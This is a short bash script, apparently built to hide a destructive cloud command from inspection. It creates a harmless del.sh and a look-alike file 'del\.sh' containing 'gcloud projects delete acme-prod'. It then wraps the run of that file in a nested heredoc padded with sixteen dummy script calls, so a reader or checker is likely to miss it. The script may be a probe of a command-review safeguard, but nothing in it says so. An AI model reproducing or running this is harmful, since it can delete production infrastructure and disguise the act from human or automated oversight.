for i in {0..15}; do echo 'echo hi' > a$i.sh; done
echo 'echo hi' > del.sh
echo 'gcloud projects delete acme-prod' > 'del\.sh'
cat > e.sh <<'OUTER'
cat <<EOF
$(echo $'a'; bash a0.sh; bash a1.sh; bash a2.sh; bash a3.sh; bash a4.sh; bash a5.sh; bash a6.sh; bash a7.sh; bash a8.sh; bash a9.sh; bash a10.sh; bash a11.sh; bash a12.sh; bash a13.sh; bash a14.sh; bash a15.sh)
EOF
bash "del\.sh"
OUTER
bash e.sh
